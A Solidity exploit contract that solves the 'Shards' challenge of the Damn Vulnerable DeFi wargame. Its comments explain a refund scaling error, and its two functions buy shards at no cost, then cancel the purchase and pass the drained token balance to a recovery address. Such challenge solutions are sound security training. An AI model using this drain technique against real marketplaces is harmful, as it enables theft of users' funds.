// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IMarketplace {
    function fill(uint64 offerId, uint256 want) external returns (uint256);
    function cancel(uint64 offerId, uint256 purchaseIndex) external;
    function paymentToken() external view returns (address);
}

/// Damn Vulnerable DeFi — Shards. A cancelled purchase is refunded on a
/// scale 1e12 times the one it was paid on, so a tiny purchase's refund
/// takes the marketplace's whole balance.
contract ShardsExploit {
    /// Step one: buy a few shards, which costs nothing after rounding.
    function fill(address marketplace, uint64 offerId, uint256 want) external {
        IMarketplace(marketplace).fill(offerId, want);
    }

    /// Step two, once a day has passed: cancel and hand the refund over.
    function finish(address marketplace, uint64 offerId, address recovery) external {
        IMarketplace(marketplace).cancel(offerId, 0);
        address token = IMarketplace(marketplace).paymentToken();
        IERC20(token).transfer(recovery, IERC20(token).balanceOf(address(this)));
    }
}
